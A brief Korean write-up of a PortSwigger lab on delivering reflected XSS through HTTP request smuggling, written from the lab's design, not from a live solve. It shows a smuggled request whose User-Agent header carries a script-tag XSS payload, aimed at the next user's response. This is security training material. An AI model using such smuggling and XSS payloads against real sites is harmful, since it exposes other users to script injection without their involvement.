# HTTP 요청 스머글링으로 Reflected XSS 전달하기

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/exploiting/lab-deliver-reflected-xss)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

요청 스머글링으로 반사 XSS를 다른 사용자에게 전달.

## 풀이

숨긴 요청에 반사 XSS 벡터(예: User-Agent 반사 지점)를 담아 다음 사용자에게 응답되게 한다.

```
0

GET /post?postId=5 HTTP/1.1
User-Agent: a"><script>alert(1)</script>
...
```

## 포인트

- 피해자 상호작용 없이 XSS가 전달된다.
